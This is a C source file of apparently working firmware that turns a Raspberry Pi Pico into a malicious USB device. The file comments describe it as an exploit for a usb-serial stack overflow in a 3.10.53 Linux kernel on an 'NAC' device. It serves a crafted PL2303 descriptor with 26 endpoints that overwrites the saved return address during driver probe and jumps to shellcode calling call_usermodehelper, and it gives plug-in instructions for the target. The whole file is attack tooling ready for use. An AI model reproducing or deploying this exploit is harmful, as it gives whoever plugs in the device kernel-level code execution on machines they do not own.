/*
 * RP2040 bare-metal USB device for the NAC usb-serial stack overflow.
 *
 * Serves the same crafted PL2303 (067b:2303) config descriptor as
 * nac_pwn.py: 26 bulk-IN endpoints, endpoint #25 overwrites saved LR
 * in usb_serial_probe() on the NXP 3.10.53 kernel, probe returns into
 * a 252-byte shellcode blob that calls call_usermodehelper.
 *
 * raw-gadget is NOT needed: this firmware drives the RP2040's USB
 * controller directly, serving descriptors as ep0 bytes without
 * instantiating the 26 fake endpoints.
 *
 * Usage: flash nac_pwn.uf2 to a Pico, plug its USB port into the
 * target's USB socket.  Debug output on UART0 (GPIO 0 TX, 1 RX).
 */
#include <stdio.h>
#include <string.h>

#include "pico/stdlib.h"
#include "hardware/regs/usb.h"
#include "hardware/structs/usb.h"
#include "hardware/irq.h"
#include "hardware/resets.h"

#include "payload.h"

/* ------------------------------------------------------------------ */
/* constants                                                          */
/* ------------------------------------------------------------------ */

#define EP0_MAX_PKT   64
#define EP0_BUF_OFS   0x100u   /* offset of EP0 data buffer in DPRAM */

/* buffer-control register bits (single-buffer, lower 16 bits) */
#define BC_FULL   (1u << 15)
#define BC_LAST   (1u << 14)
#define BC_PID1   (1u << 13)
#define BC_STALL  (1u << 11)
#define BC_AVAIL  (1u << 10)

/* ------------------------------------------------------------------ */
/* descriptors parsed from the blob                                   */
/* ------------------------------------------------------------------ */

static const uint8_t *dev_desc;
static uint16_t       dev_desc_len;
static const uint8_t *cfg_desc;
static uint16_t       cfg_desc_len;

/* minimal string descriptors — enough for enumeration */
static const uint8_t str0[]      = {4, 3, 0x09, 0x04}; /* English (US) */
static const uint8_t str_empty[] = {2, 3};               /* empty string */

/* canned responses */
static const uint8_t status_resp[] = {0x00, 0x00};
static const uint8_t config_resp[] = {0x01};

/* ------------------------------------------------------------------ */
/* EP0 transfer state                                                 */
/* ------------------------------------------------------------------ */

static const uint8_t *ep0_in_ptr;
static uint16_t       ep0_in_rem;
static bool           ep0_pid;          /* true = DATA1 */
static bool           ep0_out_is_status;

static uint8_t        pending_addr;
static bool           addr_pending;

static volatile bool  addressed;
static volatile bool  mounted;

/* ------------------------------------------------------------------ */
/* helpers                                                            */
/* ------------------------------------------------------------------ */

static inline uint8_t *ep0_buf(void) {
    return (uint8_t *)(USBCTRL_DPRAM_BASE + EP0_BUF_OFS);
}

static inline uint16_t min16(uint16_t a, uint16_t b) {
    return a < b ? a : b;
}

static void parse_blob(void) {
    /* blob format: u32(0) | config_desc | device_desc(18B) */
    dev_desc     = payload_blob + payload_blob_len - 18;
    dev_desc_len = 18;
    cfg_desc     = payload_blob + 4;
    cfg_desc_len = payload_blob_len - 4 - 18;
}

/* ------------------------------------------------------------------ */
/* EP0 IN primitives                                                  */
/* ------------------------------------------------------------------ */

static void ep0_in_arm(const uint8_t *data, uint16_t len) {
    memcpy(ep0_buf(), data, len);
    uint32_t val = BC_FULL | BC_AVAIL | len;
    if (ep0_pid) val |= BC_PID1;
    ep0_pid = !ep0_pid;
    usb_dpram->ep_buf_ctrl[0].in = val;
}

static void ep0_in_start(const uint8_t *data, uint16_t total) {
    uint16_t chunk = min16(total, EP0_MAX_PKT);
    ep0_in_ptr = data + chunk;
    ep0_in_rem = total - chunk;
    ep0_in_arm(data, chunk);
}

static void ep0_in_zlp(void) {
    ep0_in_ptr = NULL;
    ep0_in_rem = 0;
    uint32_t val = BC_FULL | BC_AVAIL;
    if (ep0_pid) val |= BC_PID1;
    ep0_pid = !ep0_pid;
    usb_dpram->ep_buf_ctrl[0].in = val;
}

/* ------------------------------------------------------------------ */
/* EP0 OUT / STALL                                                    */
/* ------------------------------------------------------------------ */

static void ep0_out_arm_status(void) {
    ep0_out_is_status = true;
    usb_dpram->ep_buf_ctrl[0].out = BC_PID1 | BC_AVAIL;
}

static void ep0_out_arm_data(uint16_t len) {
    ep0_out_is_status = false;
    uint32_t val = BC_AVAIL | min16(len, EP0_MAX_PKT);
    if (ep0_pid) val |= BC_PID1;
    usb_dpram->ep_buf_ctrl[0].out = val;
}

static void ep0_stall(void) {
    usb_dpram->ep_buf_ctrl[0].in  = BC_AVAIL | BC_STALL;
    usb_dpram->ep_buf_ctrl[0].out = BC_AVAIL | BC_STALL;
}

/* ------------------------------------------------------------------ */
/* SETUP handler                                                      */
/* ------------------------------------------------------------------ */

static void handle_setup(void) {
    /* SDK 2.x merged setup_packet_low/high into a single setup_packet[8];
     * both start at DPRAM offset 0, so the byte offsets below are unchanged. */
#if PICO_SDK_VERSION_MAJOR >= 2
    volatile uint8_t *sp = usb_dpram->setup_packet;
#else
    volatile uint8_t *sp = (volatile uint8_t *)&usb_dpram->setup_packet_low;
#endif
    uint8_t  rt = sp[0];
    uint8_t  rq = sp[1];
    uint16_t wv = sp[2] | ((uint16_t)sp[3] << 8);
    uint16_t wl = sp[6] | ((uint16_t)sp[7] << 8);

    /* reset EP0 IN state — new SETUP overrides any pending transfer */
    ep0_pid = true;    /* first data packet after SETUP is DATA1 */
    ep0_in_ptr = NULL;
    ep0_in_rem = 0;
    ep0_out_is_status = false;

    printf("ctl 0x%02x req=0x%02x val=0x%04x len=%u\n", rt, rq, wv, wl);

    if (rt & 0x80) {
        /* ---- device-to-host (IN data stage) ---- */
        if (rq == 0x06) {                          /* GET_DESCRIPTOR */
            uint8_t dtype = wv >> 8;
            if (dtype == 1) {                       /* Device */
                ep0_in_start(dev_desc, min16(wl, dev_desc_len));
            } else if (dtype == 2) {                /* Configuration */
                ep0_in_start(cfg_desc, min16(wl, cfg_desc_len));
            } else if (dtype == 3) {                /* String */
                if ((wv & 0xFF) == 0)
                    ep0_in_start(str0, min16(wl, sizeof(str0)));
                else
                    ep0_in_start(str_empty, min16(wl, sizeof(str_empty)));
            } else {
                ep0_stall();
            }
        } else if (rq == 0x00) {                    /* GET_STATUS */
            ep0_in_start(status_resp, min16(wl, sizeof(status_resp)));
        } else if (rq == 0x08) {                    /* GET_CONFIGURATION */
            ep0_in_start(config_resp, min16(wl, sizeof(config_resp)));
        } else {
            ep0_stall();
        }
    } else {
        /* ---- host-to-device (OUT or no-data) ---- */
        if (rq == 0x05) {                           /* SET_ADDRESS */
            pending_addr = wv & 0x7F;
            addr_pending = true;
            ep0_in_zlp();
        } else if (rq == 0x09) {                    /* SET_CONFIGURATION */
            printf("SET_CONFIGURATION(%u) - probe runs now\n", wv);
            mounted = true;
            ep0_in_zlp();
        } else if (wl > 0) {
            /* unknown OUT with data — receive, then ACK */
            ep0_out_arm_data(wl);
        } else {
            /* unknown zero-length — ACK */
            ep0_in_zlp();
        }
    }
}

/* ------------------------------------------------------------------ */
/* buffer-completion handlers                                         */
/* ------------------------------------------------------------------ */

static void handle_ep0_in_done(void) {
    if (addr_pending) {
        usb_hw->dev_addr_ctrl = pending_addr;
        addr_pending = false;
        addressed = true;
    }

    if (ep0_in_rem > 0) {
        /* more data to send */
        uint16_t chunk = min16(ep0_in_rem, EP0_MAX_PKT);
        ep0_in_arm(ep0_in_ptr, chunk);
        ep0_in_ptr += chunk;
        ep0_in_rem -= chunk;
    } else if (ep0_in_ptr) {
        /* all IN data sent — wait for OUT status ZLP from host */
        ep0_in_ptr = NULL;
        ep0_out_arm_status();
    }
}

static void handle_ep0_out_done(void) {
    if (!ep0_out_is_status) {
        /* received OUT data from an unknown request — ACK with IN ZLP */
        ep0_in_zlp();
    }
    /* else: status ZLP received, transfer complete — nothing to do */
}

/* ------------------------------------------------------------------ */
/* IRQ handler                                                        */
/* ------------------------------------------------------------------ */

static void __isr isr_usbctrl(void) {
    uint32_t ints = usb_hw->ints;

    if (ints & USB_INTS_BUS_RESET_BITS) {
        usb_hw->sie_status = USB_SIE_STATUS_BUS_RESET_BITS;
        usb_hw->dev_addr_ctrl = 0;
        addressed = false;
        mounted   = false;
        addr_pending = false;
        printf("bus reset\n");
    }

    if (ints & USB_INTS_SETUP_REQ_BITS) {
        usb_hw->sie_status = USB_SIE_STATUS_SETUP_REC_BITS;
        handle_setup();
    }

    if (ints & USB_INTS_BUFF_STATUS_BITS) {
        uint32_t buf = usb_hw->buf_status;
        usb_hw->buf_status = buf;   /* W1C */

        if (buf & USB_BUFF_STATUS_EP0_IN_BITS)
            handle_ep0_in_done();
        if (buf & USB_BUFF_STATUS_EP0_OUT_BITS)
            handle_ep0_out_done();
    }
}

/* ------------------------------------------------------------------ */
/* USB controller init                                                */
/* ------------------------------------------------------------------ */

static void usb_device_init(void) {
    reset_block(RESETS_RESET_USBCTRL_BITS);
    unreset_block_wait(RESETS_RESET_USBCTRL_BITS);

    memset(usb_dpram, 0, sizeof(*usb_dpram));

    usb_hw->main_ctrl = USB_MAIN_CTRL_CONTROLLER_EN_BITS;

    usb_hw->muxing = USB_USB_MUXING_TO_PHY_BITS
                   | USB_USB_MUXING_SOFTCON_BITS;

    usb_hw->pwr = USB_USB_PWR_VBUS_DETECT_BITS
                | USB_USB_PWR_VBUS_DETECT_OVERRIDE_EN_BITS;

    usb_hw->sie_ctrl = USB_SIE_CTRL_EP0_INT_1BUF_BITS;

    usb_hw->inte = USB_INTS_BUFF_STATUS_BITS
                 | USB_INTS_BUS_RESET_BITS
                 | USB_INTS_SETUP_REQ_BITS;

    irq_set_exclusive_handler(USBCTRL_IRQ, isr_usbctrl);
    irq_set_enabled(USBCTRL_IRQ, true);

    /* pull D+ high — announces a full-speed device to the host */
    usb_hw->sie_ctrl |= USB_SIE_CTRL_PULLUP_EN_BITS;
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */

int main(void) {
    stdio_init_all();

    gpio_init(PICO_DEFAULT_LED_PIN);
    gpio_set_dir(PICO_DEFAULT_LED_PIN, GPIO_OUT);

    parse_blob();
    printf("nac_pwn rp2040: blob %u B, cfg %u B, dev %u B\n",
           payload_blob_len, cfg_desc_len, dev_desc_len);
    printf("PLUG INTO TARGET NOW\n");

    usb_device_init();

    /* LED status loop:
     * slow blink  — waiting for connection
     * fast blink  — addressed, enumerating
     * solid       — SET_CONFIGURATION sent (exploit triggered)
     */
    for (;;) {
        if (mounted) {
            gpio_put(PICO_DEFAULT_LED_PIN, 1);
            sleep_ms(500);
        } else if (addressed) {
            gpio_put(PICO_DEFAULT_LED_PIN, 1);
            sleep_ms(100);
            gpio_put(PICO_DEFAULT_LED_PIN, 0);
            sleep_ms(100);
        } else {
            gpio_put(PICO_DEFAULT_LED_PIN, 1);
            sleep_ms(250);
            gpio_put(PICO_DEFAULT_LED_PIN, 0);
            sleep_ms(750);
        }
    }
}
